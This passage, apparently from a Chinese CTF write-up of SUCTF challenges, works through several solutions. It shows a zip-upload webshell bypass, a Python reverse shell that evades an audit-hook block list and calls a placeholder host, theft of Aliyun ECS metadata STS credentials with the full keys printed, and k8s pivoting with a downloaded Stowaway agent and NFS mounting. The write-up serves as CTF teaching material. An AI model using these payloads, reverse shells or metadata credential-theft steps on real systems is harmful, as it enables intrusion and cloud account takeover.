 
"zip_open_failed"
;

 
}

 
if
 
(
!
check_content
(
$zip
))
 
{

 
return
 
"malicious_content_detected"
;

 
}

 
$randomDir
 
=
 
'tmp_'
.
md5
(
uniqid
()
.
rand
(
0
,
 
99999
));

 
$path
 
=
 
$basePath
 
.
 
DIRECTORY_SEPARATOR
 
.
 
$randomDir
;

 
if
 
(
!
mkdir
(
$path
,
 
0777
,
 
true
))
 
{

 
// echo "Fail to create directory";

 
$zip
->
close
();

 
return
 
"mkdir_failed"
;

 
}

 
if
 
(
!
$zip
->
extractTo
(
$path
))
 
{

 
// echo "Fail to extract zip file";

 
$zip
->
close
();

 
}

 
for
 
(
$i
 
=
 
0
;
 
$i
 
<
 
$zip
->
numFiles
;
 
$i
++
)
 
{

 
$fileInfo
 
=
 
$zip
->
statIndex
(
$i
);

 
$fileName
 
=
 
$fileInfo
[
'name'
];

 
if
 
(
!
check_extension
(
$fileName
,
 
$path
))
 
{

 
// echo "Unsupported file extension";

 
continue
;

 
}

 
if
 
(
!
file_rename
(
$path
,
 
$fileName
))
 
{

 
// echo "File rename failed";

 
continue
;

 
}

 
}

 
if
 
(
!
move_file
(
$path
,
 
$basePath
))
 
{

 
$zip
->
close
();

 
// echo "Fail to move file";

 
return
 
"move_failed"
;

 
}

 
rmdir
(
$path
);

 
$zip
->
close
();

 
return
 
true
;

}

$uploadDir
 
=
 
__DIR__
 
.
 
DIRECTORY_SEPARATOR
 
.
 
'upload/suimages/'
;

if
 
(
!
is_dir
(
$uploadDir
))
 
{

 
mkdir
(
$uploadDir
,
 
0777
,
 
true
);

}

if
 
(
isset
(
$_FILES
[
'file'
])
 
&&
 
$_FILES
[
'file'
][
'error'
]
 
===
 
UPLOAD_ERR_OK
)
 
{

 
$uploadedFile
 
=
 
$_FILES
[
'file'
];

 
$zipname
 
=
 
$uploadedFile
[
'tmp_name'
];

 
$path
 
=
 
$uploadDir
;

 
$result
 
=
 
unzip
(
$zipname
,
 
$path
);

 
if
 
(
$result
 
===
 
true
)
 
{

 
header
(
"Location: index.html?status=success"
);

 
exit
();

 
}
 
else
 
{

 
header
(
"Location: index.html?status=
$result
"
);

 
exit
();

 
}

}
 
else
 
{

 
header
(
"Location: index.html?status=file_error"
);

 
exit
();

}
```

看得出来是在上传的时候就解压压缩包了,那说明我们是不是可以在上传压缩包让他解压的时候出错,这里也不能 zipslip ,于是就去搜索找到了相关的文章

https://www.leavesongs.com/PENETRATION/after-phpcms-upload-vul.html https://twe1v3.top/2022/10/CTF%E4%B8%ADzip%E6%96%87%E4%BB%B6%E7%9A%84%E4%BD%BF%E7%94%A8/#%E5%88%A9%E7%94%A8%E5%A7%BF%E5%8A%BFonezip%E6%8A%A5%E9%94%99%E8%A7%A3%E5%8E%8B

黑名单拼接绕过就行

| 1 2 3 4 5 6 7 8 9 10 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10
```

| import zipfile import io mf = io . BytesIO () with zipfile . ZipFile ( mf , mode = "w" , compression = zipfile . ZIP_STORED ) as zf : zf . writestr ( 'sssss.php' , b '''@<?php $a = "sy"."s"."tem"; $a("cat /seef1ag_getfl4g");?>''' ) zf . writestr ( 'A' * 5000 , b 'AAAAA' ) with open ( "shell.zip" , "wb" ) as f : f . write ( mf . getvalue ()) |

```
import
 
zipfile

import
 
io

mf
 
=
 
io
.
BytesIO
()

with
 
zipfile
.
ZipFile
(
mf
,
 
mode
=
"w"
,
 
compression
=
zipfile
.
ZIP_STORED
)
 
as
 
zf
:

 
zf
.
writestr
(
'sssss.php'
,
 
b
'''@<?php $a = "sy"."s"."tem"; $a("cat /seef1ag_getfl4g");?>'''
)

 
zf
.
writestr
(
'A'
*
5000
,
 
b
'AAAAA'
)

with
 
open
(
"shell.zip"
,
 
"wb"
)
 
as
 
f
:

 
f
.
write
(
mf
.
getvalue
())
```

### SU_easyk8s_on_aliyun(REALLY VERY EASY)

k8s 系列的官方 wp

https://pastebin.eson.cloud/?6c58736b0c0517e6#EfJLZqD78EKLVXvBMaNwa3prArcVA1gRwvptfk9ThzTW (pass:SUCTF)

这里先获取个 shell ,简单的反弹 shell 的 payload 回来会是 python 的环境而不是 bash ，看得出这里得绕过一个 audit.py 里面的内容 audit.py

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38

39

40

41

42

43
```

| ##audit.py import sys DEBUG = False def audit_hook ( event , args ): audit_functions = { "os.system" : { "ban" : True }, "subprocess.Popen" : { "ban" : True }, "subprocess.run" : { "ban" : True }, "subprocess.call" : { "ban" : True }, "subprocess.check_call" : { "ban" : True }, "subprocess.check_output" : { "ban" : True }, "_posixsubprocess.fork_exec" : { "ban" : True }, "os.spawn" : { "ban" : True }, "os.spawnlp" : { "ban" : True }, "os.spawnv" : { "ban" : True }, "os.spawnve" : { "ban" : True }, "os.exec" : { "ban" : True }, "os.execve" : { "ban" : True }, "os.execvp" : { "ban" : True }, "os.execvpe" : { "ban" : True }, "os.fork" : { "ban" : True }, "shutil.run" : { "ban" : True }, "ctypes.dlsym" : { "ban" : True }, "ctypes.dlopen" : { "ban" : True } } if event in audit_functions : if DEBUG : print ( f "[DEBUG] found event { event } " ) policy = audit_functions [ event ] if policy [ "ban" ]: strr = f "AUDIT BAN : Banning FUNC:[ { event } ] with ARGS: { args } " print ( strr ) raise PermissionError ( f "[AUDIT BANNED] { event } is not allowed." ) else : strr = f "[DEBUG] AUDIT ALLOW : Allowing FUNC:[ { event } ] with ARGS: { args } " print ( strr ) return sys . addaudithook ( audit_hook ) |

```
##audit.py

import
 
sys

DEBUG
 
=
 
False

def
 
audit_hook
(
event
,
 
args
):

 
audit_functions
 
=
 
{

 
"os.system"
:
 
{
"ban"
:
 
True
},

 
"subprocess.Popen"
:
 
{
"ban"
:
 
True
},

 
"subprocess.run"
:
 
{
"ban"
:
 
True
},

 
"subprocess.call"
:
 
{
"ban"
:
 
True
},

 
"subprocess.check_call"
:
 
{
"ban"
:
 
True
},

 
"subprocess.check_output"
:
 
{
"ban"
:
 
True
},

 
"_posixsubprocess.fork_exec"
:
 
{
"ban"
:
 
True
},

 
"os.spawn"
:
 
{
"ban"
:
 
True
},

 
"os.spawnlp"
:
 
{
"ban"
:
 
True
},

 
"os.spawnv"
:
 
{
"ban"
:
 
True
},

 
"os.spawnve"
:
 
{
"ban"
:
 
True
},

 
"os.exec"
:
 
{
"ban"
:
 
True
},

 
"os.execve"
:
 
{
"ban"
:
 
True
},

 
"os.execvp"
:
 
{
"ban"
:
 
True
},

 
"os.execvpe"
:
 
{
"ban"
:
 
True
},

 
"os.fork"
:
 
{
"ban"
:
 
True
},

 
"shutil.run"
:
 
{
"ban"
:
 
True
},

 
"ctypes.dlsym"
:
 
{
"ban"
:
 
True
},

 
"ctypes.dlopen"
:
 
{
"ban"
:
 
True
}

 
}

 
if
 
event
 
in
 
audit_functions
:

 
if
 
DEBUG
:

 
print
(
f
"[DEBUG] found event 
{
event
}
"
)

 
policy
 
=
 
audit_functions
[
event
]

 
if
 
policy
[
"ban"
]:

 
strr
 
=
 
f
"AUDIT BAN : Banning FUNC:[
{
event
}
] with ARGS: 
{
args
}
"

 
print
(
strr
)

 
raise
 
PermissionError
(
f
"[AUDIT BANNED]
{
event
}
 is not allowed."
)

 
else
:

 
strr
 
=
 
f
"[DEBUG] AUDIT ALLOW : Allowing FUNC:[
{
event
}
] with ARGS: 
{
args
}
"

 
print
(
strr
)

 
return

sys
.
addaudithook
(
audit_hook
)
```

经典的 pyjail 一下，找一个能绕过 audit 的 payload 改一下

https://xz.aliyun.com/t/12647?time__1311=GqGxuDRiYiwxlrzG7DyGQjb2if0ox#toc-37

| 1 |

```
1
```

| import socket , os , _posixsubprocess ; s = socket . socket (); s . connect (( "xxxx" , 9999 )); [ os . dup2 ( s . fileno (), fd ) for fd in ( 0 , 1 , 2 )]; _posixsubprocess . fork_exec ([ b "/bin/bash" , "-c" , b "echo b64-payload | base64 -d | bash -i" ], [ b "/bin/bash" ], True , (), None , None , - 1 , - 1 , - 1 , - 1 , - 1 , - 1 , * ( os . pipe ()), False , False , False , None , None , None , - 1 , None , False ) |

```
import
 
socket
,
 
os
,
 
_posixsubprocess
;
 
s
=
socket
.
socket
();
 
s
.
connect
((
"xxxx"
,
9999
));
 
[
os
.
dup2
(
s
.
fileno
(),
fd
)
 
for
 
fd
 
in
 
(
0
,
1
,
2
)];
 
_posixsubprocess
.
fork_exec
([
b
"/bin/bash"
,
 
"-c"
,
 
b
"echo b64-payload | base64 -d | bash -i"
],
 
[
b
"/bin/bash"
],
 
True
,
 
(),
 
None
,
 
None
,
 
-
1
,
 
-
1
,
 
-
1
,
 
-
1
,
 
-
1
,
 
-
1
,
 
*
(
os
.
pipe
()),
 
False
,
 
False
,
 
False
,
 
None
,
 
None
,
 
None
,
 
-
1
,
 
None
,
 
False
)
```

开两个端口的第一个返回的是 python 的环境，第二个返回的是 bash shell ，然后如果不用 echo b64 | base64-d |bash -i 而是只有 /bin/bash 然后手动输入反弹 bash shell 的 payload 成功率巨低无比。。。
题目名提示了也在 aliyun 上，可以去找 aliyun 的元数据在哪里

https://developer.aliyun.com/article/1626332#:~:text=%E5%90%84%E5%A4%A7%E4%BA%91%E5%85%83%E6%95%B0%E6%8D%AE,%EF%BC%9Ahttp%3A%2F%2F169.254.169.254%2F

https://help.aliyun.com/zh/ecs/user-guide/view-instance-metadata?spm=a2c6h.12873639.article-detail.4.411f3ff64G0pqs

这里直接在 ECS (反弹到的 shell )里面获取 sts

| 1 2 3 4 5 6 7 8 9 10 11 12 13 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13
```

| curl -H "X-aliyun-ecs-metadata-token: $TOKEN " http://100.100.100.200/latest/meta-data/ram/security-credentials/oss-root </latest/meta-data/ram/security-credentials/oss-root % Total % Received % Xferd Average Speed Time Time Time Current Dload Upload Total Spent Left Speed 100 893 100 893 0 0 28858 0 --:--:-- --:--:-- --:--:-- 29766 { "AccessKeyId" : "STS.NSy4dsFrQgg9T1Sn86HEpSfGm" , "AccessKeySecret" : "9ogWdxi5Qff2Fna38xknBakmgdjQfdo5JgNWuSTMQKUt" , "Expiration" : "2025-01-13T15:30:13Z" , "SecurityToken" : "CAIS1AJ1q6Ft5B2yfSjIr5DMf97Hq61w0KXSVhfiijhjRMpcvKPsjzz2IHhMdHRqBe0ctvQ+lG5W6/4YloltTtpfTEmBc5I179Fd6VqqZNTZqcy74qwHmYS1RXadFEZ2VAI4zb+rIunGc9KBNnrm9EYqs5aYGBymW1u6S+7r7bdsctUQWCShcDNCH604DwB+qcgcRxCzXLTXRXyMuGfLC1dysQdRkH527b/FoveR8R3Dllb3uIR3zsbTWsH6MZc1Z8wkDovsjbArKvL7vXQOu0QQxsBfl7dZ/DrLhNaZDmRK7g+OW+iuqYU3fFIjOvVgQ/4V/KaiyKUioIzUjJ+y0RFKIfHnm/ES9DUVqiGtOpRKVr5RHd6TUxxGwgIOoQY+nSmQwGPJReJb+udQu7JKc2gIYBv0ZNFJ1n7EnGlNRYbLXu/Ir1QXq3esyb6gQz4rK4KNHstGUvdUGoABAn1BUz7d7A/upOPE4w5ha3QAIyrqx7EgAlz/SWDlebYSWq5znabX0kKWtpuV6+oyJj01bbVoAV35NSu3P9Snk1Gu7e7fUmuWow+PKQed8YjGF9EQWdanrh6ynUSbzpbltvdPGhG7+HRVOsT7OjQz6gJplt44R5e4cXOlXNhayTAgAA==" , "LastUpdated" : "2025-01-13T09:30:13Z" , "Code" : "Success" } |

```
curl -H 
"X-aliyun-ecs-metadata-token: 
$TOKEN
"
 http://100.100.100.200/latest/meta-data/ram/security-credentials/oss-root

</latest/meta-data/ram/security-credentials/oss-root 

 % Total % Received % Xferd Average Speed Time Time Time Current

 Dload Upload Total Spent Left Speed

100
 
893
 
100
 
893
 
0
 
0
 
28858
 
0
 --:--:-- --:--:-- --:--:-- 
29766

 
{

 
"AccessKeyId"
 : 
"STS.NSy4dsFrQgg9T1Sn86HEpSfGm"
,

 
"AccessKeySecret"
 : 
"9ogWdxi5Qff2Fna38xknBakmgdjQfdo5JgNWuSTMQKUt"
,

 
"Expiration"
 : 
"2025-01-13T15:30:13Z"
,

 
"SecurityToken"
 : 
"CAIS1AJ1q6Ft5B2yfSjIr5DMf97Hq61w0KXSVhfiijhjRMpcvKPsjzz2IHhMdHRqBe0ctvQ+lG5W6/4YloltTtpfTEmBc5I179Fd6VqqZNTZqcy74qwHmYS1RXadFEZ2VAI4zb+rIunGc9KBNnrm9EYqs5aYGBymW1u6S+7r7bdsctUQWCShcDNCH604DwB+qcgcRxCzXLTXRXyMuGfLC1dysQdRkH527b/FoveR8R3Dllb3uIR3zsbTWsH6MZc1Z8wkDovsjbArKvL7vXQOu0QQxsBfl7dZ/DrLhNaZDmRK7g+OW+iuqYU3fFIjOvVgQ/4V/KaiyKUioIzUjJ+y0RFKIfHnm/ES9DUVqiGtOpRKVr5RHd6TUxxGwgIOoQY+nSmQwGPJReJb+udQu7JKc2gIYBv0ZNFJ1n7EnGlNRYbLXu/Ir1QXq3esyb6gQz4rK4KNHstGUvdUGoABAn1BUz7d7A/upOPE4w5ha3QAIyrqx7EgAlz/SWDlebYSWq5znabX0kKWtpuV6+oyJj01bbVoAV35NSu3P9Snk1Gu7e7fUmuWow+PKQed8YjGF9EQWdanrh6ynUSbzpbltvdPGhG7+HRVOsT7OjQz6gJplt44R5e4cXOlXNhayTAgAA=="
,

 
"LastUpdated"
 : 
"2025-01-13T09:30:13Z"
,

 
"Code"
 : 
"Success"

}
```

然后就是经典的导入 aliyuncli 就行

| 1 2 3 4 |

```
1

2

3

4
```

| aliyun configure --profile default --mode StsToken aliyun oss ls aliyun oss ls oss://suctf-flag-bucket --all-versions aliyun oss cp oss://suctf-flag-bucket/oss-flag ./ --version-id CAEQmwIYgYDA6Lad1qIZIiAyMjBhNWVmMDRjYzY0MDI3YjhiODU3ZDQ2MDc1MjZhOA-- |

```
aliyun configure --profile default --mode StsToken

aliyun oss ls

aliyun oss ls oss://suctf-flag-bucket --all-versions

aliyun oss cp oss://suctf-flag-bucket/oss-flag ./ --version-id CAEQmwIYgYDA6Lad1qIZIiAyMjBhNWVmMDRjYzY0MDI3YjhiODU3ZDQ2MDc1MjZhOA--
```

### SU_easyk8s

复现的,这里问了 ZianTT 师傅
先看个 env ,可以知道 apiserver 为 10.43.0.1 (这里先内网转发一下)

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29
```

| env KUBERNETES_SERVICE_PORT_HTTPS = 443 PYTHON_SHA256 = 9cf9427bee9e2242e3877dd0f6b641c1853ca461f39d6503ce260a59c80bf0d9 KUBERNETES_SERVICE_PORT = 443 HOSTNAME = ctf-deployment-7c85579b84-vb542 PYTHON_VERSION = 3.13.1 PWD = /app SUCTF_SVC_PORT_5000_TCP_ADDR = 10.43.8.117 LINES = 24 HOME = / SUCTF_SVC_SERVICE_PORT = 5000 KUBERNETES_PORT_443_TCP = tcp://10.43.0.1:443 COLUMNS = 80 GPG_KEY = 7169605F62C751356D054A26A821E680E5FA6305 SUCTF_SVC_PORT = tcp://10.43.8.117:5000 WERKZEUG_SERVER_FD = 3 SHLVL = 4 KUBERNETES_PORT_443_TCP_PROTO = tcp KUBERNETES_PORT_443_TCP_ADDR = 10.43.0.1 SUCTF_SVC_PORT_5000_TCP_PORT = 5000 LC_CTYPE = C.UTF-8 SUCTF_SVC_SERVICE_HOST = 10.43.8.117 KUBERNETES_SERVICE_HOST = 10.43.0.1 KUBERNETES_PORT = tcp://10.43.0.1:443 KUBERNETES_PORT_443_TCP_PORT = 443 PATH = /usr/local/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin SUCTF_SVC_PORT_5000_TCP_PROTO = tcp SUCTF_SVC_PORT_5000_TCP = tcp://10.43.8.117:5000 _ = /usr/bin/env |

```
env

KUBERNETES_SERVICE_PORT_HTTPS
=
443

PYTHON_SHA256
=
9cf9427bee9e2242e3877dd0f6b641c1853ca461f39d6503ce260a59c80bf0d9

KUBERNETES_SERVICE_PORT
=
443

HOSTNAME
=
ctf-deployment-7c85579b84-vb542

PYTHON_VERSION
=
3.13.1

PWD
=
/app

SUCTF_SVC_PORT_5000_TCP_ADDR
=
10.43.8.117

LINES
=
24

HOME
=
/

SUCTF_SVC_SERVICE_PORT
=
5000

KUBERNETES_PORT_443_TCP
=
tcp://10.43.0.1:443

COLUMNS
=
80

GPG_KEY
=
7169605F62C751356D054A26A821E680E5FA6305

SUCTF_SVC_PORT
=
tcp://10.43.8.117:5000

WERKZEUG_SERVER_FD
=
3

SHLVL
=
4

KUBERNETES_PORT_443_TCP_PROTO
=
tcp

KUBERNETES_PORT_443_TCP_ADDR
=
10.43.0.1

SUCTF_SVC_PORT_5000_TCP_PORT
=
5000

LC_CTYPE
=
C.UTF-8

SUCTF_SVC_SERVICE_HOST
=
10.43.8.117

KUBERNETES_SERVICE_HOST
=
10.43.0.1

KUBERNETES_PORT
=
tcp://10.43.0.1:443

KUBERNETES_PORT_443_TCP_PORT
=
443

PATH
=
/usr/local/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

SUCTF_SVC_PORT_5000_TCP_PROTO
=
tcp

SUCTF_SVC_PORT_5000_TCP
=
tcp://10.43.8.117:5000

_
=
/usr/bin/env
```

| 1 2 3 4 5 6 7 |

```
1

2

3

4

5

6

7
```

| ./linux_x64_admin -l 2222 -s 111 cd /tmp curl https://ghproxy.cn/https://github.com/ph4ntonn/Stowaway/releases/downl oad/v2.2/linux x64 agent -o ./agent chmod +x agent agent -c xxxx 2222 -s 111 |

```
./linux_x64_admin -l 
2222
 -s 
111

cd
 /tmp

curl https://ghproxy.cn/https://github.com/ph4ntonn/Stowaway/releases/downl

oad/v2.2/linux x64 agent -o ./agent

chmod +x agent

agent -c xxxx 
2222
 -s 
111
```

于是这里去扫 10.43.0.1/16 的段的 ptr 服务,这里用这个工具扫 https://gist.github.com/nirohfeld/c596898673ead369cb8992d97a1c764e

| 1 2 3 4 5 6 |

```
1

2

3

4

5

6
```

| 10.43.0.1 -> kubernetes.default.svc.cluster.local. 10.43.0.10 -> kube-dns.kube-system.svc.cluster.local. 10.43.8.117 -> suctf-svc.default.svc.cluster.local. 10.43.109.180 -> metrics-server.kube-system.svc.cluster.local. 10.43.116.179 -> kube-state-metrics.lens-metrics.svc.cluster.local. 10.43.140.10 -> nginx-ingress-controller.ingress |

```
10.43.0.1 -> kubernetes.default.svc.cluster.local.

10.43.0.10 -> kube-dns.kube-system.svc.cluster.local.

10.43.8.117 -> suctf-svc.default.svc.cluster.local.

10.43.109.180 -> metrics-server.kube-system.svc.cluster.local.

10.43.116.179 -> kube-state-metrics.lens-metrics.svc.cluster.local.

10.43.140.10 -> nginx-ingress-controller.ingress
```

看到了好几个 metrics server

| 1 2 3 4 |

```
1

2

3

4
```

| 10.43.109.180:443 10.43.116.179:8080 10.43.140.10:80 10.43.140.10:443 |

```
10.43.109.180:443

10.43.116.179:8080

10.43.140.10:80

10.43.140.10:443
```

一个一个访问在 10.43.116.179:8080

发现了 NFS 挂载,于是将内网 NFS 地址代理出来,然后挂载就有 flag 了

| 1 2 3 4 5 |

```
1

2

3

4

5
```

| ( node 0 ) >> forward 2049 172.x.x.211:2049 [ * ] Trying to listen on 0.0.0.0:2049...... [ * ] Waiting for agent ' s response...... [ * ] Forward start successfully! ( node 0 ) >> |

```
(
node 0
)
 >> forward 
2049
 172.x.x.211:2049

[
*
]
 Trying to listen on 0.0.0.0:2049......

[
*
]
 Waiting 
for
 agent
'
s response......

[
*
]
 Forward start successfully!

(
node 0
)
 >>
```

| 1 2 |

```
1

2
```

| sudo mount -t nfs 127.0.0.1:/ /var/k8s cat /var/k8s/flag.txt |

```
sudo mount -t nfs 127.0.0.1:/ /var/k8s

cat /var/k8s/flag.txt
```
